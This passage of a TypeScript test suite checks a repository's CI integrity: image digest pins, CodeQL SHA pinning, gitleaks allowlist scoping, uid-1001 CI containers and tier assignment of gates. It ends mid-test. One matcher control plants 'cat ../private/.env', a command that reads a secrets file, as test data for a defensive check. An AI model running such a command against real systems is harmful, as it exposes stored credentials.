		).toEqual([]);
	});

	// Rule 12b (2026-09-26) — ONE pgvector digest across the hosted tier and the
	// local gate. .github/dependabot.yml's `docker-compose /ci` entry bumps ONLY
	// ci/compose.yml (Dependabot does not update workflow `services:`/`container:`
	// images, dependabot-core#5819), so without this gate its PR would silently make
	// `ci:local --docker` judge against a different Postgres than db.yml's jobs. With
	// it, that PR is red until the workflow pins move in the same PR. Measured on the
	// digest (the bytes), never the tag spelling; binds both workflow tiers.
	test('every pgvector image in the workflows equals ci/compose.yml’s digest (one Postgres, two tiers)', () => {
		const PGVECTOR =
			/^\s*(?:image|container):\s*pgvector\/pgvector[^\s@#]*@sha256:([0-9a-f]{64})/gm;
		const digestsIn = (src: string) => [...src.matchAll(PGVECTOR)].map((m) => m[1] as string);
		// Controls: both spellings (compose's `name:tag@digest`, the workflows' bare
		// `name@digest`) yield the digest; an unrelated image yields nothing.
		const d = 'a'.repeat(64);
		expect(digestsIn(`    image: pgvector/pgvector:pg18@sha256:${d}\n`)).toEqual([d]);
		expect(digestsIn(`    image: pgvector/pgvector@sha256:${d} # pg18\n`)).toEqual([d]);
		expect(digestsIn(`    image: postgres@sha256:${d}\n`)).toEqual([]);

		const composeDigests = digestsIn(read('ci/compose.yml'));
		// Guards the guard: the compose service renamed or re-spelled would leave
		// nothing to compare against and every workflow pin would "match" vacuously.
		expect(
			composeDigests,
			'ci/compose.yml must pin exactly one pgvector image by digest',
		).toHaveLength(1);
		const [composeDigest] = composeDigests;

		const workflowPins = allWorkflows.flatMap(({ rel, src }) =>
			digestsIn(src).map((digest) => ({ rel, digest })),
		);
		// Guards the guard: db.yml's `db` and `instance` services are the copies this
		// rule exists for — zero found means the scan went blind, not that all agree.
		expect(
			workflowPins.length,
			'no pgvector image found under the workflows — the scan went blind (or the hosted jobs now start pgvector from ci/compose.yml: then retire this rule with its reason)',
		).toBeGreaterThan(0);
		const offenders = workflowPins
			.filter(({ digest }) => digest !== composeDigest)
			.map(
				({ rel, digest }) => `${rel}: pgvector@sha256:${digest} ≠ ci/compose.yml ${composeDigest}`,
			);
		expect(
			offenders,
			'The hosted tier and the local gate must run the SAME Postgres bytes. A Dependabot bump of ci/compose.yml moves only that copy — move every workflow pin in the same PR:',
		).toEqual([]);
	});

	test('every codeql-action step is pinned to the same SHA (init and analyze cannot split)', () => {
		const CODEQL_USES = /uses:\s*github\/codeql-action\/[a-z-]+@([0-9a-f]{40})/g;
		const bySha = new Map<string, string[]>();
		for (const { rel, src } of allWorkflows) {
			for (const [line, sha] of [...src.matchAll(CODEQL_USES)].map(
				(m) => [m[0] as string, m[1] as string] as const,
			)) {
				bySha.set(sha, [...(bySha.get(sha) ?? []), `${rel}: ${line}`]);
			}
		}
		// Guards the guard: rename the workflow or the action and this would pass over an
		// empty map, proving nothing — the same zero-length trap the ledger gates carry.
		expect(
			bySha.size,
			'No SHA-pinned github/codeql-action step found in any workflow. Either CodeQL was removed (then delete this rule deliberately) or the pin grammar changed and this gate is now blind.',
		).toBeGreaterThan(0);
		expect(
			[...bySha.entries()].map(([sha, where]) => `${sha}: ${where.join(' | ')}`),
			'The codeql-action steps are pinned to DIFFERENT commits. `init` builds the database `analyze` consumes; across majors that run fails. Bump every codeql-action line to one SHA in one change — Dependabot proposes them separately and cannot know they are one dependency:',
		).toHaveLength(1);
	});

	// The secret scanner's config is the one place where "make the alert go away" and
	// "fix the leak" look identical in a diff. Keep the default ruleset load-bearing.
	test('the gitleaks config extends the default ruleset instead of replacing it', () => {
		const src = read('.gitleaks.toml');
		expect(
			/^\s*useDefault\s*=\s*true\s*$/m.test(src),
			'.gitleaks.toml must set `[extend] useDefault = true`. Without it, our two allowlists REPLACE ~170 upstream provider rules and the scan reports a clean repo because it stopped looking — and GitLab loads this same file wholesale through .gitlab/secret-detection-ruleset.toml, so the blindness would be on both platforms at once.',
		).toBe(true);
	});

	// Rule 20 (T1-17 / S11, 2026-11-12) — an allowlist path never whitelists a shipped tree.
	describe('the gitleaks allowlist paths are scoped to what they excuse (rule 20)', () => {
		/** The two shipped minified-bundle prefixes the "we ship verbatim" block names. */
		const SHIPPED_BUNDLE_PREFIXES = ['client/dedalo/lib/', 'publication/.*/docu/ui/'];
		interface Allowlist {
			readonly description?: string;
			readonly paths?: string[];
		}
		const allowlists = (Bun.TOML.parse(read('.gitleaks.toml')) as { allowlists: Allowlist[] })
			.allowlists;
		const listed = Bun.spawnSync(['git', 'ls-files'], { cwd: repoRoot, stdout: 'pipe' });
		const files = new TextDecoder().decode(listed.stdout).split('\n').filter(Boolean);
		const matching = (pattern: string): string[] =>
			files.filter((file) => new RegExp(pattern).test(file));
		/**
		 * One file, by name: a LITERAL path — an optional `^` or `(^|/)` anchor, then
		 * only path characters and `\.` escapes, end-anchored. Any other regex
		 * syntax (`[^\n]+`, `\S+`, `\w*`, `.`, `?`, `{n}`, `|`) can name a tree
		 * (T1-17 review: `^vendor/[^\n]+$` passed the old wildcard-spelling check).
		 */
		const isExactFile = (pattern: string): boolean =>
			/^(\^|\(\^\|\/\))?([A-Za-z0-9_/-]|\\\.)+\$$/.test(pattern) && !pattern.endsWith('/$');

		test('the census is not blind', () => {
			expect(files.length).toBeGreaterThan(1000);
			expect(allowlists.flatMap((list) => list.paths ?? []).length).toBeGreaterThanOrEqual(5);
			// (`client/dedalo/lib/` matches nothing today: a stale prefix excuses nothing.)
			expect(matching('publication/.*/docu/ui/').length).toBeGreaterThan(0);
			// Control: the old prefix is a shipped tree (the predicate below would red it).
			expect(matching('^vendor/').length).toBeGreaterThan(0);
			expect(isExactFile('^vendor/')).toBe(false);
			expect(isExactFile('(^|/)scripts/ci/bun_pin_hashes\\.ts$')).toBe(true);
			expect(isExactFile('^vendor/symfony/mime/MimeTypes\\.php$')).toBe(true);
			// End-anchored wildcards are trees, whatever their spelling.
			for (const tree of [
				'^vendor/[^\\n]+$',
				'^vendor/\\S+$',
				'^vendor/\\w*/x\\.js$',
				'^vendor/.$',
				'^vendor/(a|b)\\.js$',
			])
				expect(isExactFile(tree), tree).toBe(false);
		});

		test('a path matching a tracked file is an exact file (or a named shipped-bundle prefix)', () => {
			// Spelling AND outcome: a literal path that still matches more than one
			// tracked file (an unanchored name repeated across trees) is a tree too.
			const broad = allowlists
				.flatMap((list) => list.paths ?? [])
				.filter((pattern) => !SHIPPED_BUNDLE_PREFIXES.includes(pattern))
				.filter((pattern) => matching(pattern).length > 0)
				.filter((pattern) => !isExactFile(pattern) || matching(pattern).length > 1);
			expect(
				broad,
				'A .gitleaks.toml allowlist path matches tracked files with a prefix: every file under it, present and future, is out of the scan. List the exact file(s) the finding was in:',
			).toEqual([]);
		});

		test('a history-only block matches no tracked file', () => {
			// A block that SAYS its files are gone: history-only, deleted, existed only before.
			const saysGone = /history-only|deleted from the|existed only/i;
			const history = allowlists.filter(
				(list) => saysGone.test(list.description ?? '') && (list.paths ?? []).length > 0,
			);
			expect(history.length).toBeGreaterThanOrEqual(1);
			const live = history
				.flatMap((list) => list.paths ?? [])
				.flatMap((pattern) => matching(pattern).map((file) => `${pattern} → ${file}`));
			expect(
				live,
				'A history-only allowlist path matches a file in the tree — its description is false and the file is unscanned:',
			).toEqual([]);
		});
	});

	// Rule 1b (2026-09-26) — ONE CI IMAGE on every host (scripts/lib/ci_image.ts). Until
	// this date only ci:local ran the image: GitHub ran bare ubuntu-latest + setup-bun +
	// apt at run time, GitLab bare oven/bun as root (no git; root defeats the uid gates),
	// so a local green predicted neither and CI stayed the debugger.
	//
	// WHAT IS MEASURED, and why not "lock == checkout". The outcome that matters is that
	// a tier runs in an image built from THIS checkout's definition — so, IN the image
	// (DEDALO_CI_IMAGE=1), /etc/dedalo-ci-image must equal the checkout's fingerprint.
	// That is green where ci:local builds a not-yet-published definition, and red on a
	// host still running the locked older build: the "publish, then `bun run
	// ci:image:pin`" signal. Asserting lock == checkout here instead DEADLOCKED (review
	// 2026-09-26): a Dockerfile/.bun-version change was red in hermetic, so the pre-push
	// gate refused the push that ci-image.yml needs in order to publish it. The lock's
	// freshness is nightly's `ci:image:pin --check` (tier_wiring leg D credits it).
	// Rule 1c (2026-10-02) — the CI image carries every package the product image does.
	test('the CI image apt-installs every package the product image does (measured, minus reasoned debt)', () => {
		const product = aptInstalledPackages(read('Dockerfile'));
		const ci = aptInstalledPackages(read('ci/Dockerfile'));
		// Floors: a parser that read nothing would make the superset vacuous.
		expect(product.size, 'read no package from the product Dockerfile').toBeGreaterThan(10);
		expect(ci.size, 'read no package from ci/Dockerfile').toBeGreaterThan(10);
		for (const anchor of [
			'imagemagick',
			'libheif-plugin-aomenc',
			'ffmpeg',
			'ghostscript',
			'ocrmypdf',
		]) {
			expect(product.has(anchor), `product Dockerfile: ${anchor} not read`).toBe(true);
			// The CI side's reader sees the same names (a ci/Dockerfile reader that missed
			// one would report it "missing" and push a needless debt row).
			expect(ci.has(anchor), `ci/Dockerfile: ${anchor} not read`).toBe(true);
		}
		const missing = [...product].filter((p) => !ci.has(p) && !(p in CI_IMAGE_MISSING_PACKAGES));
		expect(
			missing,
			'the product image installs these and the CI image does not — a gate on the hosts measures a toolchain that does not ship. Add them to ci/Dockerfile through the publish flow (engineering/CI.md "The pin"):',
		).toEqual([]);
		// Shrink-only, and never stale: an excused package must really be missing, and
		// must really be one the product image installs.
		for (const [pkg, reason] of Object.entries(CI_IMAGE_MISSING_PACKAGES)) {
			expect(
				product.has(pkg),
				`${pkg}: excused but the product image no longer installs it — delete the row`,
			).toBe(true);
			expect(
				ci.has(pkg),
				`${pkg}: excused but ci/Dockerfile installs it now — delete the row`,
			).toBe(false);
			expect(reason.length, `${pkg}: an exemption carries a reason`).toBeGreaterThan(40);
		}
	});

	test('POSITIVE CONTROL: the apt reader sees both Dockerfile spellings and ignores comments', () => {
		const planted = [
			'# apt-get install -y commented-out',
			'RUN apt-get update \\',
			' && apt-get install -y --no-install-recommends \\',
			'      ffmpeg imagemagick \\',
			'      git \\',
			' && rm -rf /var/lib/apt/lists/*',
			'RUN set -eux; \\',
			'    apt-get install -y --no-install-recommends \\',
			'      poppler-utils ghostscript; \\',
			'    rm -rf /var/lib/apt/lists/*',
		].join('\n');
		expect([...aptInstalledPackages(planted)].sort()).toEqual([
			'ffmpeg',
			'ghostscript',
			'git',
			'imagemagick',
			'poppler-utils',
		]);
	});

	test('every tier on every host runs the ONE locked CI image, as uid 1001, built from THIS definition', () => {
		const lock = readCiImageLock(repoRoot);
		// The lock names the publishing repository — or, during the repository move ONLY,
		// the named legacy one (scripts/lib/ci_image.ts CI_IMAGE_LEGACY). The legacy name
		// lives exactly as long as a pin uses it: once `bun run ci:image:pin` has moved
		// the lock to CI_IMAGE_NAME this goes RED until CI_IMAGE_LEGACY is set to null,
		// so the transition cannot outlive its reason (engineering/CI.md "Moving the CI
		// image repository").
		if (CI_IMAGE_LEGACY === null) {
			expect(lock.image, 'ci/image.json names another repository').toBe(CI_IMAGE_NAME);
		} else {
			expect(CI_IMAGE_LEGACY.reason.length, 'CI_IMAGE_LEGACY carries a reason').toBeGreaterThan(40);
			expect(
				lock.image,
				`ci/image.json no longer pins the legacy ${CI_IMAGE_LEGACY.name}: the repository move is done — set CI_IMAGE_LEGACY = null in scripts/lib/ci_image.ts (then retire the old package)`,
			).toBe(CI_IMAGE_LEGACY.name);
		}

		// (a) IN the image: the image IS this checkout's definition.
		if (process.env.DEDALO_CI_IMAGE === '1') {
			expect(
				readFileSync('/etc/dedalo-ci-image', 'utf8').trim(),
				'this tier runs in a CI image built from ANOTHER ci/Dockerfile/.bun-version. Once ci-image.yml has published this definition: bun run ci:image:pin (engineering/CI.md "The pin")',
			).toBe(ciImageFingerprint(repoRoot));
		}

		// (b) Every digest literal on either host is the lock's, and the updater's file
		//     list is exactly the files holding one (else ci:image:pin leaves one behind).
		const hosts = [...allWorkflows, { rel: '.gitlab-ci.yml', src: read('.gitlab-ci.yml') }];
		const holders: string[] = [];
		for (const { rel, src } of hosts) {
			const refs = [...src.matchAll(CI_IMAGE_REF)];
			// A dedalo-ci digest under a name the regex does not accept would be invisible
			// to the updater and to every leg below — count them independently.
			const anyName = [...src.matchAll(/dedalo-ci@sha256:/g)].length;
			expect(
				refs.length,
				`${rel}: a dedalo-ci@sha256 literal under a repository other than ${CI_IMAGE_NAME}${CI_IMAGE_LEGACY ? ` / ${CI_IMAGE_LEGACY.name}` : ''}`,
			).toBe(anyName);
			if (refs.length === 0) continue;
			holders.push(rel);
			for (const m of refs) {
				expect(`${m[1]}@${m[2]}`, `${rel}: a dedalo-ci pin that is not ci/image.json's`).toBe(
					lockedImageRef(lock),
				);
			}
		}
		expect(
			[...holders].sort(),
			'CI_IMAGE_REFERENCES (scripts/lib/ci_image.ts) must list exactly the files holding a dedalo-ci digest',
		).toEqual([...CI_IMAGE_REFERENCES].sort());

		// (c) Every job that runs a tier root runs IN the image as uid 1001 — per job, on
		//     both hosts. Jobs are found line by line (a trailing comment, a `run: |`
		//     block, `./scripts/…` all count), and EVERY tier-root mention on a code line
		//     must fall inside a found job, so the finder cannot go blind on one job.
		const TIER_ROOT = /(?:^|[\s"'])(?:\.\/)?scripts\/ci\/(?:hermetic|db_tier|instance_tier)\.sh\b/;
		const jobsOf = (src: string, indent: number) => {
			const key = new RegExp(`^ {${indent}}([A-Za-z0-9_.-]+):\\s*(?:#.*)?$`);
			const lines = src.split('\n');
			let inJobs = indent === 0; // GitLab jobs are top-level keys
			const jobs: Array<{ name: string; body: string[] }> = [];
			let orphanMentions = 0;
			for (const line of lines) {
				if (indent > 0 && /^jobs:\s*(?:#.*)?$/.test(line)) {
					inJobs = true;
					continue;
				}
				if (indent > 0 && /^\S/.test(line) && !/^jobs:/.test(line)) inJobs = false;
				const m = inJobs ? line.match(key) : null;
				if (m) {
					jobs.push({ name: m[1] as string, body: [] });
					continue;
				}
				const code = line.trim().startsWith('#') ? '' : line;
				const current = jobs.at(-1);
				if (inJobs && current && (line.trim() === '' || /^\s/.test(line))) current.body.push(line);
				else if (TIER_ROOT.test(code)) orphanMentions++;
			}
			return {
				tierJobs: jobs
					.filter((j) => j.body.some((l) => !l.trim().startsWith('#') && TIER_ROOT.test(l)))
					.map((j) => ({ name: j.name, body: j.body.join('\n') })),
				orphanMentions,
			};
		};
		const IMAGE = `${CI_IMAGE_NAME_PATTERN}@sha256:[0-9a-f]{64}`;
		const githubInImage = (body: string) =>
			new RegExp(
				String.raw`^ {4}container:\s*(?:#.*)?\n(?: {6}.*\n)*? {6}image:\s*${IMAGE}\s*$`,
				'm',
			).test(body) &&
			/^ {4}container:\s*(?:#.*)?\n(?: {6}.*\n)*? {6}options:[^\n]*--user 1001\b/m.test(body);
		const gitlabInImage = (body: string) =>
			new RegExp(String.raw`^ {2}image:\s*\n(?: {4}.*\n)*? {4}name:\s*${IMAGE}\s*$`, 'm').test(
				body,
			) && /^ {2}image:\s*\n(?: {4}.*\n)*? {4}docker:\s*\n {6}user:\s*"1001"\s*$/m.test(body);

		// Controls: a trailing comment, a `run: |` block and `./scripts/…` are all found;
		// an in-image job is told from a bare one; a mention outside any job is counted.
		const d = '0'.repeat(64);
		const control = jobsOf(
			`jobs:\n  a: # note\n    container:\n      image: ${CI_IMAGE_NAME}@sha256:${d}\n      options: --user 1001\n    steps:\n      - run: |\n          bash ./scripts/ci/db_tier.sh\n  b:\n    steps:\n      - run: bash scripts/ci/hermetic.sh\n`,
			2,
		);
		expect(control.tierJobs.map((j) => [j.name, githubInImage(`${j.body}\n`)])).toEqual([
			['a', true],
			['b', false],
		]);
		const glControl = jobsOf(
			`hermetic:\n  image:\n    name: ${CI_IMAGE_NAME}@sha256:${d}\n    docker:\n      user: "1001"\n  script:\n    - bash scripts/ci/hermetic.sh\n`,
			0,
		);
		expect(glControl.tierJobs.map((j) => gitlabInImage(`${j.body}\n`))).toEqual([true]);

		const bare: string[] = [];
		let found = 0;
		const scan = (rel: string, src: string, indent: number, inImage: (b: string) => boolean) => {
			const { tierJobs, orphanMentions } = jobsOf(src, indent);
			expect(orphanMentions, `${rel}: a tier root invoked outside any job the finder sees`).toBe(0);
			for (const job of tierJobs) {
				found++;
				if (!inImage(`${job.body}\n`)) bare.push(`${rel}#${job.name}`);
			}
		};
		for (const { rel, src } of allWorkflows) {
			if (rel.startsWith(`${join('.github', 'workflows')}/`)) scan(rel, src, 2, githubInImage);
		}
		scan('.gitlab-ci.yml', read('.gitlab-ci.yml'), 0, gitlabInImage);
		// Anti-vacuity: GitHub's hermetic/db/instance + GitLab's hermetic.
		expect(found, 'tier jobs found on both hosts').toBeGreaterThanOrEqual(4);
		expect(
			bare,
			'a job running a tier root outside the locked CI image as uid 1001 (GitHub: container: image + options --user 1001; GitLab: image: name + docker: user "1001"):',
		).toEqual([]);
	});

	// Owner ruling 2026-12-08: the db job's container shares the runner VM's PID
	// namespace. Without it PID 1 and every process run as uid 1001, nothing answers
	// `kill -0` with EPERM, and tree_backup_pid_lock_native's another-user-holder leg
	// skips on GitHub while it runs in ci:local --docker (root PID 1) — one floor, two
	// measurements, a red either way. The leg is what this option exists for.
	test('the GitHub db job container runs with --pid=host (a root PID 1, as ci:local has)', () => {
		const dbJobOptions = (src: string): string | null => {
			const job = src.match(/^ {2}db:\s*(?:#.*)?\n((?:(?: {4}.*)?\n)*)/m)?.[1] ?? '';
			const container = job.match(/^ {4}container:\s*(?:#.*)?\n((?:(?: {6}.*)?\n)*)/m)?.[1] ?? '';
			return container.match(/^ {6}options:\s*([^\n#]*)/m)?.[1]?.trim() ?? null;
		};
		// Controls: present → found; absent, or on another job → not.
		const job = (name: string, options: string) =>
			`jobs:\n  ${name}:\n    container:\n      image: x\n      # note\n      options: ${options}\n    steps:\n      - run: true\n`;
		expect(dbJobOptions(job('db', '--user 1001 --pid=host'))).toContain('--pid=host');
		expect(dbJobOptions(job('db', '--user 1001'))).not.toContain('--pid=host');
		expect(dbJobOptions(job('instance', '--user 1001 --pid=host'))).toBeNull();

		const options = dbJobOptions(read('.github/workflows/db.yml'));
		expect(options, 'db.yml has a `db:` job with container options').not.toBeNull();
		expect(options?.split(/\s+/)).toContain('--pid=host');
		expect(options?.split(/\s+/)).toContain('1001');
	});

	// RCY-414: install_host_ip_claims_native leg D proves a chgrp by a gid the runner holds
	// as a SUPPLEMENTARY group; without one the leg FAILS (never skips). Each hosted job and
	// ci:local --docker must hand uid 1001 the SAME groups for that tier — not the union
	// (review: one set for every tier made hermetic/instance differ from their jobs).
	test("each tier runs under its hosted job's supplementary groups in ci:local --docker (RCY-414)", () => {
		const jobGroups = (file: string, job: string): number[] => {
			const text = read(file);
			const body =
				text.match(new RegExp(`^ {2}${job}:\\s*(?:#.*)?\\n((?:(?: {4}.*)?\\n)*)`, 'm'))?.[1] ?? '';
			expect(body, `${file} job ${job}`).not.toBe('');
			const options =
				body
					.match(/^ {6}options:\s*([^\n#]*)/m)?.[1]
					?.trim()
					.split(/\s+/) ?? [];
			expect(options, `${file} ${job}: --user 1001`).toContain('1001');
			return options.flatMap((option, at) =>
				options[at - 1] === '--group-add' ? [Number(option)] : [],
			);
		};
		const HOSTED: Record<string, [string, string]> = {
			hermetic: ['.github/workflows/ci.yml', 'hermetic'],
			db: ['.github/workflows/db.yml', 'db'],
			instance: ['.github/workflows/db.yml', 'instance'],
		};
		expect(Object.keys(HOSTED).sort()).toEqual(TIERS.map((tier) => tier.id).sort());
		for (const tier of TIERS) {
			const [file, job] = HOSTED[tier.id] as [string, string];
			expect([...tier.supplementaryGroups], `${tier.id} ↔ ${file} ${job}`).toEqual(
				jobGroups(file, job),
			);
		}
		// leg D's own need: the db job has one (anti-vacuity)
		expect(jobGroups('.github/workflows/db.yml', 'db').length).toBeGreaterThan(0);
		// the driver applies the tier's file, never a fixed set
		expect(DRIVER_SCRIPT).toContain('setpriv --reuid=1001 --regid=0 "$tier_groups" --');
		expect(DRIVER_SCRIPT).not.toMatch(/--groups=\d/);
		for (const tier of TIERS) {
			expect(setprivGroups(tier)).toBe(
				tier.supplementaryGroups.length === 0
					? '--clear-groups'
					: `--groups=${tier.supplementaryGroups.join(',')}`,
			);
			expect(groupsFileName(tier)).toBe(stepsFileName(tier).replace(/\.lst$/, '.groups'));
		}
		expect(DRIVER_SCRIPT).toContain(
			'tier_groups=$(cat "/ci-in/steps/$(basename "$DEDALO_CI_TIER_SCRIPT" .sh).groups")',
		);
	});

	// Binds to BOTH tiers: the self-hosted jobs now live in workflows-selfhosted/, and the
	// invariant has to travel with them or it silently stops guarding anything.
	test('self-hosted workflows running parity/verify set ORACLE_REQUIRED: "1"', () => {
		for (const { rel, src } of allWorkflows) {
			if (!targetsSelfHosted(src)) continue;
			const runsOracleGates =
				src.includes('test/parity') ||
				src.includes('scripts/verify.ts') ||
				/\bbun test\b/.test(src);
			if (!runsOracleGates) continue;
			expect(src, `${rel}: self-hosted oracle-gated job must set ORACLE_REQUIRED: "1"`).toContain(
				'ORACLE_REQUIRED: "1"',
			);
		}
	});

	test('the GitHub hermetic jobs and .gitlab-ci.yml invoke the shared hermetic.sh', () => {
		// main.yml (push-to-master hermetic) was DELETED 2026-09-02: ci.yml fires on
		// pull_request + push to every landing branch (tier_wiring leg G), so it was a
		// second hermetic run on the same push carrying no information.
		for (const file of ['.github/workflows/ci.yml', '.gitlab-ci.yml']) {
			expect(read(file), `${file}: hermetic tier must run scripts/ci/hermetic.sh`).toContain(
				'scripts/ci/hermetic.sh',
			);
		}
	});

	// Rule 3c — every tripwire has exactly ONE executing home. NOT_HERMETIC is an
	// ASSIGNMENT to the DB tier, not an excuse: its key set and db_tier.sh's
	// DB_TIER_TRIPWIRES must be EQUAL. Without that equality "excluded from
	// hermetic" still meant "runs nowhere" — and the registration trap was live:
	// wiring a DB gate into HERMETIC_TRIPWIRES to make it run SOMEWHERE reddened
	// its own NOT_HERMETIC row. Now a DB gate registers on the DB tier, where it
	// belongs, and "runs on no tier" is mechanically impossible.
	test('every tripwire runs on exactly one executing tier (hermetic.sh XOR db_tier.sh)', () => {
		const hermetic = new Set(hermeticTripwires());
		const dbTier = dbTierTripwires();
		const verify = verifyTripwires();
		const excluded = verify.filter((t) => !hermetic.has(t));

		for (const t of excluded) {
			expect(
				NOT_HERMETIC.has(t),
				`${t} runs on NO executing tier: it is in verify.ts TRIPWIRES but not in ` +
					'hermetic.sh, and carries no assignment. Wire it into HERMETIC_TRIPWIRES ' +
					'(re-verify it DB-less first, with DB_PORT closed) or assign it to the DB ' +
					'tier: a NOT_HERMETIC row naming the live dependency PLUS the matching ' +
					'DB_TIER_TRIPWIRES entry in scripts/ci/db_tier.sh.',
			).toBe(true);
		}

		// Stale rows are red in both directions.
		const verifySet = new Set(verify);
		for (const t of NOT_HERMETIC.keys()) {
			expect(verifySet.has(t), `NOT_HERMETIC lists ${t}, which is no longer a tripwire`).toBe(true);
			expect(
				hermetic.has(t),
				`NOT_HERMETIC lists ${t} as un-hostable, but hermetic.sh now runs it — delete the row AND its db_tier.sh entry`,
			).toBe(false);
		}

		// THE ASSIGNMENT, exact in both directions. Equality rather than ⊆ is
		// deliberate, and each direction closes a real hole:
		//  - a NOT_HERMETIC key missing from db_tier.sh is a gate excused but not
		//    running — the original hole, back;
		//  - a db_tier.sh entry with no NOT_HERMETIC row is a gate running with no
		//    written reason — the list rots into a dumping ground;
		//  - combined with the hermetic-disjointness check above, equality also
		//    FORBIDS a gate on both tiers. That would burn hosted-Postgres minutes
		//    re-proving what the hermetic tier already proved, and dissolves the
		//    one-stated-home property this rule exists to create. A gate that ever
		//    genuinely needs both (behaviour differs with a DB present) is a
		//    deliberate rule change with its reason written here, not a quiet overlap.
		// Equality also gives D ⊆ verify.ts for free, so the DB tier needs no
		// separate subset rule of its own.
		expect([...dbTier].sort()).toEqual([...NOT_HERMETIC.keys()].sort());
	});

	// The DB tier's WIRING: db_tier.sh alone is a script nothing runs. Before
	// 2026-08-25 these 19 gates ran on NO executing tier precisely because the only
	// DB workflow lived in workflows-selfhosted/, which GitHub does not execute.
	test('the hosted DB tier is wired: db.yml invokes db_tier.sh and declares its service image', () => {
		const src = read('.github/workflows/db.yml');
		expect(src, '.github/workflows/db.yml: the DB tier must run scripts/ci/db_tier.sh').toContain(
			'scripts/ci/db_tier.sh',
		);
		expect(
			/^\s*services:/m.test(src),
			'.github/workflows/db.yml: no services: block — the tier needs its own Postgres; without one the DB gates die at connect and the run is noise, not a gate',
		).toBe(true);
		expect(
			[...src.matchAll(/^\s*image:\s*(\S+)/gm)].length,
			'.github/workflows/db.yml: the services: block declares no image:, so the digest-pin rule would pass over nothing',
		).toBeGreaterThan(0);
	});

	/**
	 * Rule 13 — db_tier.sh must not require ../private/.env. See the header for
	 * the measured breakage: the tier's guard call hard-failed on the file every
	 * GitHub run, so "wired" meant "never reached" from the day the tier landed.
	 */
	test('no hosted tier script contains a command that requires ../private/.env (rule 13)', () => {
		// Positive controls FIRST — a matcher that cannot catch the planted
		// offender proves nothing about a clean scan. Each control is one of the
		// three shapes the matcher claims to catch, plus the two shapes it must
		// NOT catch (the flagged guard call, and a comment discussing the file).
		expect(
			privateEnvOffenders('cat ../private/.env'),
			'matcher control: a direct ../private/.env read must be flagged — the matcher is blind and this rule is vacuous',
		).toHaveLength(1);
		expect(
			privateEnvOffenders('bash scripts/ci/env_guard.sh'),
			'matcher control: a bare env_guard.sh call (check 2 hard-fails on the missing file) must be flagged',
		).toHaveLength(1);
		expect(
			privateEnvOffenders('bash scripts/ci/link_siblings.sh'),
			'matcher control: link_siblings.sh materializes the sibling ../private tree and must be flagged',
		).toHaveLength(1);
		expect(
			privateEnvOffenders('bash scripts/ci/env_guard.sh --no-private-env'),
			'matcher control: the flagged guard call is the SANCTIONED form and must NOT be flagged',
		).toHaveLength(0);
		expect(
			privateEnvOffenders('# the tier needs no ../private/.env'),
			'matcher control: comments must stay free to discuss the file they forswear',
		).toHaveLength(0);

		for (const tier of hostedTierScripts()) {
			expect(
				privateEnvOffenders(effectiveSource(tier)),
				`${tier} (or a script it sources) requires ../private/.env, which never exists on a hosted runner: the tier dies before its gates and they run NOWHERE while reporting as wired — the exact never-reached state measured 2026-08-25. Compose the config in-process (scripts/ci/hosted_env.sh) or pass --no-private-env to env_guard.sh:`,
			).toEqual([]);
		}

		// Guard the guard, both halves: the bun-pin check must still be reached
		// (deleting the env_guard call would also pass the scan above), and
		// env_guard.sh must still HAVE a private-env check for its self-hosted
		// callers — if check 2 were deleted outright, --no-private-env would be
		// skipping nothing and the flag's meaning silently rots.
		for (const tier of suiteBuildingTiers()) {
			expect(
				effectiveSource(tier).includes('env_guard.sh --no-private-env'),
				`${tier} no longer calls env_guard.sh at all — the scan is happy but the bun-pin verification is gone; keep the call with --no-private-env`,
			).toBe(true);
		}
		const guard = read('scripts/ci/env_guard.sh');
		expect(
			guard.includes('REQUIRE_PRIVATE_ENV') && guard.includes('../private/.env'),
			'env_guard.sh lost its skippable private-env check — --no-private-env now skips nothing, so either restore check 2 or retire the flag and this assertion together, deliberately',
		).toBe(true);
	});

	/**
	 * Rule 14 — every DIFFUSION_JOBS_TABLE / DIFFUSION_ACTIVITY_TABLE literal
	 * under scripts/ and test/ satisfies the engine's own seam-guard regex,
	 * which throws AT MODULE LOAD on violation. See the header for the latent
	 * db_tier.sh kill this closes. Three assignment shapes are scanned; an
	 * override reaching the env by a route none of them cover (e.g. a computed
	 * string) is NOT caught here — the engine's load-time throw remains the
	 * backstop, and diffusion_jobs_table_seam.test.ts proves that throw fires.
	 */
	test('diffusion table-override literals under scripts/ and test/ carry the engine prefix (rule 14)', () => {
		const guardRe = diffusionSeamGuardRegex();
		// The engine's guard must still be the prefix guard this rule narrates;
		// if it loosened to something that admits the old dedalo_ts_ci_* names,
		// the extraction "succeeded" but the rule's premise is gone.
		expect(
			guardRe.test('dedalo_ts_test_ci_diffusion_jobs'),
			'the extracted engine regex rejects the canonical dedalo_ts_test_ci_* form — the guard changed shape; re-read schema.ts before touching this rule',
		).toBe(true);
		expect(guardRe.test('dedalo_ts_ci_diffusion_jobs')).toBe(false);

		// The three assignment shapes. Key names are BUILT by concatenation in
		// the controls below so this file's own source never contains a
		// literal-assignment shape for its own scan to trip over.
		const SHAPES: readonly RegExp[] = [
			// shell parameter-expansion default:   : "${<KEY>:=some_table}"
			// (the key is spelled by the alternation — writing the real key in
			// this comment would make this file its own first offender).
			/:\s*"\$\{(DIFFUSION_(?:JOBS|ACTIVITY)_TABLE):=([a-z][a-z0-9_]*)\}"/g,
			// '=' with a QUOTED lowercase literal — TS process.env assignment and
			// the SCRATCH_*_TABLE const indirection the retry-queue /
			// delete-outcomes tests use. The quote is REQUIRED: an unquoted
			// grammar captured the leading identifier of any expression RHS
			// (`= process.env.X` yielded a phantom literal 'process'), so
			// expression assignments are deliberately not this shape's business.
			/\b([A-Z0-9_]*(?:JOBS|ACTIVITY)_TABLE)\s*=\s*'([a-z][a-z0-9_]*)'/g,
			// shell plain assignment, whole line:   KEY=some_table
			/^\s*(?:export\s+)?([A-Z0-9_]*(?:JOBS|ACTIVITY)_TABLE)=([a-z][a-z0-9_]*)\s*$/gm,
			// object/env property, with the optional readEnv(...) ?? fallback the
			// client test server uses (value may sit on the next line).
			/\b(DIFFUSION_(?:JOBS|ACTIVITY)_TABLE)\s*:\s*[\r\n\t ]*(?:readEnv\([^)]*\)\s*\?\?\s*)?'([a-z][a-z0-9_]*)'/g,
		];
		const extract = (src: string): Array<{ key: string; value: string }> => {
			const found: Array<{ key: string; value: string }> = [];
			for (const re of SHAPES) {
				for (const m of src.matchAll(re)) {
					found.push({ key: m[1] as string, value: m[2] as string });
				}
			}
			return found;
		};

		// Positive control: each shape must catch a planted bad literal, or the
		// scan below is a walk over files it cannot read.
